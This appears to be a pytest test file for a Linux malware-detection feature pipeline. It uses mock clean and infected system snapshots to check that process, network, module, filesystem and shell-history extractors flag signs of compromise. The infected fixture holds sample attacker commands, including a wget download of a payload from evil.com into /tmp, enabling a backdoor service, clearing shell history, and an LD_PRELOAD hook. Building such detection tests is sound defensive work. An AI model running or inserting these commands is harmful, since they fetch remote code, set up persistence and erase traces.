#!/usr/bin/env python3
"""Unit tests for all feature extractors in MemPersist project."""

import sys
from pathlib import Path
from typing import Dict, Any, List
import math

import pytest
import numpy as np

# Add parent directory to path for imports
sys.path.insert(0, str(Path(__file__).parent.parent))

# Import feature extractors
from feature_engineering.process_features import ProcessFeatureExtractor
from feature_engineering.network_features import NetworkFeatureExtractor
from feature_engineering.module_features import ModuleFeatureExtractor
from feature_engineering.filesystem_features import FilesystemFeatureExtractor
from feature_engineering.behavioral_features import BehavioralFeatureExtractor
from feature_engineering.combine_features import FeaturePipeline

# =============================================================================
# Mock Data Fixtures
# =============================================================================

@pytest.fixture
def empty_parsed_data() -> Dict[str, Any]:
    """Provide empty parsed data for testing."""
    return {
        'processes': [],
        'process_tree': None,
        'process_aux': [],
        'network_connections': [],
        'kernel_modules': [],
        'bash_history': [],
        'file_access': [],
        'afinfo_anomalies': [],
        'syscall_anomalies': []
    }


@pytest.fixture
def clean_parsed_data() -> Dict[str, Any]:
    """Provide clean system parsed data for testing."""
    return {
        'processes': [
            {'pid': 1, 'ppid': 0, 'name': 'systemd', 'uid': 0, 
             'exe_path': '/lib/systemd/systemd', 'create_time': '2024-01-01 00:00:00'},
            {'pid': 2, 'ppid': 0, 'name': 'kthreadd', 'uid': 0, 
             'exe_path': '', 'create_time': '2024-01-01 00:00:00'},
            {'pid': 100, 'ppid': 1, 'name': 'sshd', 'uid': 0, 
             'exe_path': '/usr/sbin/sshd', 'create_time': '2024-01-01 00:00:00'},
            {'pid': 101, 'ppid': 1, 'name': 'systemd-journald', 'uid': 0,
             'exe_path': '/lib/systemd/systemd-journald', 'create_time': '2024-01-01 00:00:00'},
            {'pid': 500, 'ppid': 1, 'name': 'bash', 'uid': 1000,
             'exe_path': '/bin/bash', 'create_time': '2024-01-01 00:00:00'},
            {'pid': 501, 'ppid': 500, 'name': 'ps', 'uid': 1000,
             'exe_path': '/bin/ps', 'create_time': '2024-01-01 00:00:00'},
        ],
        'process_tree': {
            'pid': 0, 'name': 'root', 'children': [
                {'pid': 1, 'name': 'systemd', 'children': [
                    {'pid': 100, 'name': 'sshd', 'children': []},
                    {'pid': 101, 'name': 'systemd-journald', 'children': []},
                    {'pid': 500, 'name': 'bash', 'children': [
                        {'pid': 501, 'name': 'ps', 'children': []}
                    ]}
                ]}
            ]
        },
        'process_aux': [
            {'pid': 500, 'name': 'bash', 'cmdline': 'bash', 'exe_path': '/bin/bash'},
            {'pid': 501, 'name': 'ps', 'cmdline': 'ps aux', 'exe_path': '/bin/ps'},
        ],
        'network_connections': [
            {'pid': 100, 'process_name': 'sshd', 'local_addr': '0.0.0.0', 'local_port': 22,
             'remote_addr': '0.0.0.0', 'remote_port': 0, 'state': 'LISTEN', 'protocol': 'tcp'},
            {'pid': 500, 'process_name': 'bash', 'local_addr': '192.168.1.100', 'local_port': 12345,
             'remote_addr': '8.8.8.8', 'remote_port': 53, 'state': 'ESTABLISHED', 'protocol': 'udp'},
        ],
        'kernel_modules': [
            {'name': 'ext4', 'size': 1234, 'load_address': '0xffffffffc0000000',
             'used_by': ['-'], 'path': '/lib/modules/5.15.0/kernel/fs/ext4/ext4.ko'},
            {'name': 'nf_conntrack', 'size': 5678, 'load_address': '0xffffffffc0001000',
             'used_by': ['nf_nat'], 'path': '/lib/modules/5.15.0/kernel/net/netfilter/nf_conntrack.ko'},
        ],
        'bash_history': [],
        'file_access': [],
        'afinfo_anomalies': [],
        'syscall_anomalies': []
    }


@pytest.fixture
def infected_parsed_data() -> Dict[str, Any]:
    """Provide infected system parsed data for testing."""
    return {
        'processes': [
            # Legitimate processes
            {'pid': 1, 'ppid': 0, 'name': 'systemd', 'uid': 0, 
             'exe_path': '/lib/systemd/systemd', 'create_time': '2024-01-01 00:00:00'},
            {'pid': 2, 'ppid': 0, 'name': 'kthreadd', 'uid': 0, 
             'exe_path': '', 'create_time': '2024-01-01 00:00:00'},
            {'pid': 100, 'ppid': 1, 'name': 'sshd', 'uid': 0, 
             'exe_path': '/usr/sbin/sshd', 'create_time': '2024-01-01 00:00:00'},
            
            # Suspicious: process from /tmp
            {'pid': 1337, 'ppid': 1, 'name': 'update.sh', 'uid': 0,
             'exe_path': '/tmp/update.sh', 'create_time': '2024-01-02 10:00:00'},
            {'pid': 1338, 'ppid': 1, 'name': 'evil', 'uid': 0,
             'exe_path': '/tmp/evil', 'create_time': '2024-01-02 10:00:00'},
            
            # Suspicious: orphaned process (ppid doesn't exist)
            {'pid': 9999, 'ppid': 9998, 'name': 'malware', 'uid': 1000,
             'exe_path': '/home/user/.hidden/malware', 'create_time': '2024-01-02 10:01:00'},
            
            # Suspicious: cron child
            {'pid': 6666, 'ppid': 1, 'name': 'cron', 'uid': 0,
             'exe_path': '/usr/sbin/cron', 'create_time': '2024-01-01 00:00:00'},
            {'pid': 8888, 'ppid': 6666, 'name': 'backup.sh', 'uid': 1000,
             'exe_path': '/tmp/backup.sh', 'create_time': '2024-01-02 10:02:00'},
            
            # Suspicious: high entropy name
            {'pid': 7777, 'ppid': 1, 'name': 'xK9mP2qR5nV8', 'uid': 1000,
             'exe_path': '/tmp/random', 'create_time': '2024-01-02 10:03:00'},
        ],
        'process_tree': {
            'pid': 0, 'name': 'root', 'children': [
                {'pid': 1, 'name': 'systemd', 'children': [
                    {'pid': 100, 'name': 'sshd', 'children': []},
                    {'pid': 1337, 'name': 'update.sh', 'children': []},
                    {'pid': 1338, 'name': 'evil', 'children': []},
                    {'pid': 6666, 'name': 'cron', 'children': [
                        {'pid': 8888, 'name': 'backup.sh', 'children': []}
                    ]},
                    {'pid': 7777, 'name': 'xK9mP2qR5nV8', 'children': []}
                ]}
            ]
        },
        'process_aux': [
            {'pid': 1337, 'name': 'update.sh', 
             'cmdline': '/tmp/update.sh LD_PRELOAD=/tmp/evil.so',
             'exe_path': '/tmp/update.sh'},
            {'pid': 8888, 'name': 'backup.sh',
             'cmdline': '/tmp/backup.sh', 'exe_path': '/tmp/backup.sh'},
        ],
        'network_connections': [
            # Legitimate SSH
            {'pid': 100, 'process_name': 'sshd', 'local_addr': '0.0.0.0', 'local_port': 22,
             'remote_addr': '0.0.0.0', 'remote_port': 0, 'state': 'LISTEN', 'protocol': 'tcp'},
            
            # Suspicious: port 4444 (backdoor)
            {'pid': 1337, 'process_name': 'update.sh', 'local_addr': '0.0.0.0', 'local_port': 4444,
             'remote_addr': '0.0.0.0', 'remote_port': 0, 'state': 'LISTEN', 'protocol': 'tcp'},
            
            # Suspicious: port 1337 (backdoor)
            {'pid': 1338, 'process_name': 'evil', 'local_addr': '0.0.0.0', 'local_port': 1337,
             'remote_addr': '0.0.0.0', 'remote_port': 0, 'state': 'LISTEN', 'protocol': 'tcp'},
            
            # Suspicious: external connection to unknown IP
            {'pid': 1337, 'process_name': 'update.sh', 'local_addr': '192.168.1.100', 'local_port': 12345,
             'remote_addr': '45.33.22.11', 'remote_port': 8080, 'state': 'ESTABLISHED', 'protocol': 'tcp'},
        ],
        'kernel_modules': [
            # Legitimate module
            {'name': 'ext4', 'size': 1234, 'load_address': '0xffffffffc0000000',
             'used_by': ['-'], 'path': '/lib/modules/5.15.0/kernel/fs/ext4/ext4.ko'},
            
            # Suspicious: module from /tmp
            {'name': 'evil_mod', 'size': 4096, 'load_address': '0xffffffffc0002000',
             'used_by': ['(P)'], 'path': '/tmp/evil.ko'},
        ],
        'bash_history': [
            {'pid': 500, 'command': 'systemctl enable backdoor.service', 'timestamp': '2024-01-02 10:00:00'},
            {'pid': 500, 'command': 'wget http://evil.com/payload.sh -O /tmp/payload.sh', 'timestamp': '2024-01-02 10:01:00'},
            {'pid': 500, 'command': 'chmod +x /tmp/payload.sh', 'timestamp': '2024-01-02 10:02:00'},
            {'pid': 500, 'command': 'history -c', 'timestamp': '2024-01-02 10:03:00'},
        ],
        'file_access': [
            {'pid': 1337, 'process_name': 'update.sh', 'file_path': '/tmp/update.sh', 'access_mode': 'w'},
            {'pid': 1337, 'process_name': 'update.sh', 'file_path': '/tmp/evil.so', 'access_mode': 'w'},
            {'pid': 1337, 'process_name': 'update.sh', 'file_path': '/etc/systemd/system/backdoor.service', 'access_mode': 'w'},
            {'pid': 500, 'process_name': 'bash', 'file_path': '/home/user/.bashrc', 'access_mode': 'w'},
            {'pid': 500, 'process_name': 'bash', 'file_path': '/etc/ld.so.preload', 'access_mode': 'r'},
        ],
        'afinfo_anomalies': [
            {'type': 'afinfo_hook', 'description': 'TCP hook detected', 'severity': 'high'}
        ],
        'syscall_anomalies': [
            {'type': 'syscall_hook', 'description': 'Syscall table modified', 'severity': 'high'}
        ]
    }


@pytest.fixture
def pipeline():
    """Provide FeaturePipeline instance."""
    return FeaturePipeline()


# =============================================================================
# Process Feature Tests
# =============================================================================

class TestProcessFeatures:
    """Test suite for ProcessFeatureExtractor."""
    
    def test_empty_input_returns_zeros(self, empty_parsed_data):
        """Test that empty input returns all zeros."""
        extractor = ProcessFeatureExtractor()
        features = extractor.extract(empty_parsed_data)
        
        # All features should be 0
        for name, value in features.items():
            assert value == 0, f"Feature {name} should be 0, got {value}"
    
    def test_clean_system_no_suspicious_processes(self, clean_parsed_data):
        """Test that clean system has no suspicious process features."""
        extractor = ProcessFeatureExtractor()
        features = extractor.extract(clean_parsed_data)
        
        print("\n=== Clean System Process Features ===")
        for name, value in features.items():
            if value != 0:
                print(f"{name}: {value}")
        
        # Suspicious features should be 0
        assert features['processes_from_tmp'] == 0
        assert features['processes_from_home'] == 0
        assert features['cron_child_count'] == 0
        assert features['processes_with_suspicious_names'] == 0
        
        # Basic counts should be correct
        assert features['total_process_count'] == 6
        assert features['root_process_count'] == 4  # systemd, kthreadd, sshd, systemd-journald
        assert features['user_process_count'] == 2  # bash, ps
    
    def test_infected_system_detects_tmp_processes(self, infected_parsed_data):
        """Test that infected system detects processes from /tmp."""
        extractor = ProcessFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        print("\n=== Infected System Process Features ===")
        for name, value in features.items():
            if value > 0:
                print(f"{name}: {value}")
        
        assert features['processes_from_tmp'] >= 3
        assert features['processes_from_home'] == 1
        assert features['orphaned_process_count'] == 1
    
    def test_orphaned_process_detection(self, infected_parsed_data):
        """Test orphaned process detection."""
        extractor = ProcessFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        assert features['orphaned_process_count'] == 1
    
    def test_systemd_child_count_excludes_whitelist(self, clean_parsed_data):
        """Test that systemd child count excludes whitelisted processes."""
        extractor = ProcessFeatureExtractor()
        features = extractor.extract(clean_parsed_data)
        
        print(f"systemd_child_count: {features['systemd_child_count']}")
        
        # Let's see what's in the whitelist
        print(f"Whitelist: {extractor.SYSTEMD_CHILD_WHITELIST}")
        
        # Let's identify all children of PID 1
        children = [p for p in clean_parsed_data['processes'] if p.get('ppid') == 1]
        print(f"Children of PID 1: {[p['name'] for p in children]}")
        
        # Check which are whitelisted
        for child in children:
            name = child.get('name', '')
            is_whitelisted = name in extractor.SYSTEMD_CHILD_WHITELIST
            print(f"  {name}: {'whitelisted' if is_whitelisted else 'NOT whitelisted'}")
        
        # In clean data, we have sshd, systemd-journald, and bash as children of PID 1
        # systemd-journald is whitelisted, sshd and bash are not
        assert features['systemd_child_count'] == 2
    
    def test_entropy_computation(self):
        """Test Shannon entropy computation."""
        extractor = ProcessFeatureExtractor()
        
        # Known entropy values
        assert extractor._compute_entropy("") == 0.0
        assert extractor._compute_entropy("aaaa") == 0.0  # All same char
        assert extractor._compute_entropy("abcd") > 1.5  # Random chars
        
        # Test with known random-looking name
        entropy = extractor._compute_entropy("xK9mP2qR5nV8")
        assert entropy > 3.0  # High entropy
    
    def test_hidden_process_detection(self, infected_parsed_data):
        """Test hidden process detection via pslist/pstree mismatch."""
        extractor = ProcessFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        print(f"hidden_process_count: {features['hidden_process_count']}")
        
        # Count processes in pslist
        pslist_count = len(infected_parsed_data['processes'])
        print(f"pslist count: {pslist_count}")
        
        # Count processes in pstree manually
        def count_tree_nodes(node):
            if not node:
                return 0
            count = 1
            for child in node.get('children', []):
                count += count_tree_nodes(child)
            return count
        
        pstree_count = count_tree_nodes(infected_parsed_data['process_tree'])
        print(f"pstree count: {pstree_count}")
        
        # The difference is hidden_process_count
        assert features['hidden_process_count'] == abs(pslist_count - pstree_count)


# =============================================================================
# Network Feature Tests
# =============================================================================

class TestNetworkFeatures:
    """Test suite for NetworkFeatureExtractor."""
    
    def test_empty_input_returns_zeros(self, empty_parsed_data):
        """Test that empty input returns all zeros."""
        extractor = NetworkFeatureExtractor()
        features = extractor.extract(empty_parsed_data)
        
        for name, value in features.items():
            assert value == 0 or value == 0.0
    
    def test_clean_ssh_not_suspicious(self, clean_parsed_data):
        """Test that clean SSH is not flagged as suspicious."""
        extractor = NetworkFeatureExtractor()
        features = extractor.extract(clean_parsed_data)
        
        print("\n=== Clean Network Features ===")
        for name, value in features.items():
            if value != 0:
                print(f"{name}: {value}")
        
        # Check suspicious ports list
        print(f"Suspicious ports: {extractor.SUSPICIOUS_PORTS}")
        print(f"Is 22 suspicious? {22 in extractor.SUSPICIOUS_PORTS}")
        
        assert features['listening_port_count'] == 1
        assert features['suspicious_ports_count'] == 0
        assert features['listening_ports_high'] == 0
    
    def test_suspicious_port_4444_detected(self, infected_parsed_data):
        """Test that port 4444 is detected as suspicious."""
        extractor = NetworkFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        print("\n=== Infected Network Features ===")
        for name, value in features.items():
            if value != 0:
                print(f"{name}: {value}")
        
        # Print all connections to see what's being counted
        for conn in infected_parsed_data['network_connections']:
            local_port = conn.get('local_port', 0)
            remote_port = conn.get('remote_port', 0)
            is_suspicious_local = local_port in extractor.SUSPICIOUS_PORTS
            is_suspicious_remote = remote_port in extractor.SUSPICIOUS_PORTS
            print(f"Connection: local={local_port} ({'suspicious' if is_suspicious_local else 'normal'}), "
                  f"remote={remote_port} ({'suspicious' if is_suspicious_remote else 'normal'})")
        
        # Should detect both 4444 and 1337
        assert features['suspicious_ports_count'] >= 2
        assert features['listening_ports_high'] >= 2
    
    def test_external_ip_detection(self):
        """Test external IP detection logic."""
        extractor = NetworkFeatureExtractor()
        
        # External IPs
        assert extractor.is_external_ip('8.8.8.8') is True
        assert extractor.is_external_ip('45.33.22.11') is True
        
        # Private IPs
        assert extractor.is_external_ip('192.168.1.100') is False
        assert extractor.is_external_ip('10.0.0.1') is False
        assert extractor.is_external_ip('172.16.0.1') is False
        
        # Loopback
        assert extractor.is_external_ip('127.0.0.1') is False
        assert extractor.is_external_ip('::1') is False
    
    def test_rfc1918_not_external(self):
        """Test that RFC1918 addresses are not external."""
        extractor = NetworkFeatureExtractor()
        
        test_ips = [
            '10.0.0.1', '10.255.255.255',
            '172.16.0.1', '172.31.255.255',
            '192.168.0.1', '192.168.255.255'
        ]
        
        for ip in test_ips:
            assert extractor.is_external_ip(ip) is False
    
    def test_ip_entropy_computation(self, infected_parsed_data):
        """Test IP entropy computation for beaconing detection."""
        extractor = NetworkFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        print(f"network_ip_entropy: {features['network_ip_entropy']}")
        
        # Extract remote IPs from connections
        remote_ips = []
        for conn in infected_parsed_data['network_connections']:
            remote_addr = conn.get('remote_addr', '')
            if remote_addr and remote_addr not in ('0.0.0.0', '::', '*'):
                remote_ips.append(remote_addr)
        
        print(f"Remote IPs: {remote_ips}")
        
        # If we have remote IPs, entropy should be > 0
        if remote_ips:
            assert features['network_ip_entropy'] > 0
        else:
            assert features['network_ip_entropy'] == 0


# =============================================================================
# Module Feature Tests
# =============================================================================

class TestModuleFeatures:
    """Test suite for ModuleFeatureExtractor."""
    
    def test_empty_input_returns_zeros(self, empty_parsed_data):
        """Test that empty input returns all zeros."""
        extractor = ModuleFeatureExtractor()
        features = extractor.extract(empty_parsed_data)
        
        for name, value in features.items():
            assert value == 0 or value == 0.0
    
    def test_legitimate_module_not_suspicious(self, clean_parsed_data):
        """Test that legitimate modules aren't flagged."""
        extractor = ModuleFeatureExtractor()
        features = extractor.extract(clean_parsed_data)
        
        assert features['module_from_tmp'] == 0
        assert features['module_from_home'] == 0
        assert features['unsigned_module_count'] == 0
    
    def test_module_from_tmp_detected(self, infected_parsed_data):
        """Test that modules from /tmp are detected."""
        extractor = ModuleFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        assert features['module_from_tmp'] == 1
        assert features['unsigned_module_count'] == 1
    
    def test_whitelist_modules_excluded(self):
        """Test that whitelisted modules aren't counted as suspicious."""
        extractor = ModuleFeatureExtractor()
        
        assert extractor._is_whitelisted_module('ext4') is True
        assert extractor._is_whitelisted_module('nvidia') is True
        assert extractor._is_whitelisted_module('bluetooth') is True
        assert extractor._is_whitelisted_module('evil_mod') is False


# =============================================================================
# Filesystem Feature Tests
# =============================================================================

class TestFilesystemFeatures:
    """Test suite for FilesystemFeatureExtractor."""
    
    def test_empty_input_returns_zeros(self, empty_parsed_data):
        """Test that empty input returns all zeros."""
        extractor = FilesystemFeatureExtractor()
        features = extractor.extract(empty_parsed_data)
        
        for name, value in features.items():
            assert value == 0 or value == 0.0
    
    def test_systemd_unit_in_etc_detected(self, infected_parsed_data):
        """Test that systemd unit in /etc/systemd is detected."""
        extractor = FilesystemFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        assert features['systemd_unit_file_count'] == 1
    
    def test_bashrc_write_detected(self, infected_parsed_data):
        """Test that .bashrc write access is detected."""
        extractor = FilesystemFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        assert features['bashrc_modification_indicator'] == 1
    
    def test_ld_so_preload_detected(self, infected_parsed_data):
        """Test that /etc/ld.so.preload access is detected."""
        extractor = FilesystemFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        assert features['ld_preload_file_exists'] == 1
    
    def test_tmp_file_count(self, infected_parsed_data):
        """Test counting of files in /tmp."""
        extractor = FilesystemFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        # Count files in /tmp from file_access
        tmp_files = [f for f in infected_parsed_data['file_access'] 
                    if f.get('file_path', '').startswith('/tmp')]
        print(f"Files in /tmp: {[f['file_path'] for f in tmp_files]}")
        
        assert features['tmp_file_count'] == len(tmp_files)


# =============================================================================
# Behavioral Feature Tests
# =============================================================================

class TestBehavioralFeatures:
    """Test suite for BehavioralFeatureExtractor."""
    
    def test_empty_history_returns_zeros(self, clean_parsed_data):
        """Test that empty bash history returns zeros."""
        extractor = BehavioralFeatureExtractor()
        features = extractor.extract(clean_parsed_data)
        
        print("\n=== Clean Behavioral Features ===")
        for name, value in features.items():
            if value != 0:
                print(f"{name}: {value}")
        
        # Clean data has no bash history, so these should be 0
        assert features['bash_history_length'] == 0
        assert features['bash_history_suspicious_commands'] == 0
        assert features['shell_history_gaps'] == 0
    
    def test_systemctl_enable_detected(self, infected_parsed_data):
        """Test that 'systemctl enable' is detected."""
        extractor = BehavioralFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        print(f"bash_history_suspicious_commands: {features['bash_history_suspicious_commands']}")
        
        assert features['bash_history_suspicious_commands'] >= 1
    
    def test_wget_tmp_pattern_detected(self, infected_parsed_data):
        """Test that wget to /tmp is detected."""
        extractor = BehavioralFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        assert features['bash_history_suspicious_commands'] >= 2
    
    def test_ld_preload_env_detected(self, infected_parsed_data):
        """Test that LD_PRELOAD in environment is detected."""
        extractor = BehavioralFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        print(f"ld_preload_env_detected: {features['ld_preload_env_detected']}")
        
        # Check process_aux for LD_PRELOAD
        for proc in infected_parsed_data['process_aux']:
            cmdline = proc.get('cmdline', '')
            if 'LD_PRELOAD' in cmdline:
                print(f"Found LD_PRELOAD in: {cmdline}")
        
        assert features['ld_preload_env_detected'] == 1
    
    def test_history_clear_detected(self, infected_parsed_data):
        """Test that 'history -c' is detected."""
        extractor = BehavioralFeatureExtractor()
        features = extractor.extract(infected_parsed_data)
        
        assert features['shell_history_gaps'] == 1


# =============================================================================
# Feature Pipeline Tests
# =============================================================================

class TestFeaturePipeline:
    """Test suite for FeaturePipeline integration."""
    
    def test_all_extractors_run_without_error(self, pipeline, infected_parsed_data):
        """Test that all extractors run without errors."""
        features = pipeline.extract_all(infected_parsed_data, "test_sample", 1)
        
        assert features is not None
        assert features['sample_id'] == "test_sample"
        assert features['label'] == 1
    
    def test_output_has_correct_feature_count(self, pipeline, infected_parsed_data):
        """Test that output has expected number of features."""
        features = pipeline.extract_all(infected_parsed_data, "test_sample", 1)
        
        # Should have sample_id, label, plus all features
        expected_count = 2 + 18 + 12 + 8 + 10 + 15  # 65 total
        assert len(features) == expected_count, f"Expected {expected_count}, got {len(features)}"
    
    def test_no_nan_values_in_output(self, pipeline, infected_parsed_data):
        """Test that no NaN values appear in features."""
        features = pipeline.extract_all(infected_parsed_data, "test_sample", 1)
        
        for name, value in features.items():
            if name not in ['sample_id', 'label']:
                assert not math.isnan(float(value)), f"NaN found in {name}"
    
    def test_all_values_are_numeric(self, pipeline, infected_parsed_data):
        """Test that all feature values are numeric."""
        features = pipeline.extract_all(infected_parsed_data, "test_sample", 1)
        
        for name, value in features.items():
            if name not in ['sample_id', 'label']:
                assert isinstance(value, (int, float)), f"{name} is {type(value)}"
    
    def test_pipeline_handles_missing_data(self, pipeline, empty_parsed_data):
        """Test that pipeline handles missing data gracefully."""
        features = pipeline.extract_all(empty_parsed_data, "empty_sample", 0)
        
        # All features should be 0
        for name, value in features.items():
            if name not in ['sample_id', 'label']:
                assert value == 0, f"{name} should be 0, got {value}"


# =============================================================================
# Edge Case Tests
# =============================================================================

class TestEdgeCases:
    """Test suite for edge cases and error handling."""
    
    def test_extremely_long_process_names(self):
        """Test handling of extremely long process names."""
        extractor = ProcessFeatureExtractor()
        data = {
            'processes': [
                {'pid': 1, 'name': 'a' * 1000, 'exe_path': '/bin/evil'}
            ]
        }
        
        features = extractor.extract(data)
        assert features['processes_with_suspicious_names'] == 1
    
    def test_ipv6_address_parsing(self):
        """Test parsing of IPv6 addresses."""
        extractor = NetworkFeatureExtractor()
        
        conn = {
            'local_addr': '[2001:db8::1]:8080',
            'remote_addr': '::1',
            'pid': 1234,
            'process_name': 'test',
            'state': 'LISTEN',
            'protocol': 'tcp'
        }
        
        parsed = extractor._parse_connection(conn)
        assert parsed is not None
    
    def test_malformed_json_recovery(self, pipeline):
        """Test recovery from malformed input."""
        malformed_data = {'processes': 'not a list'}
        
        features = pipeline.extract_all(malformed_data, "malformed", 0)
        assert features is not None


# =============================================================================
# Run tests if executed directly
# =============================================================================

if __name__ == "__main__":
    pytest.main([__file__, "-v", "--tb=short"])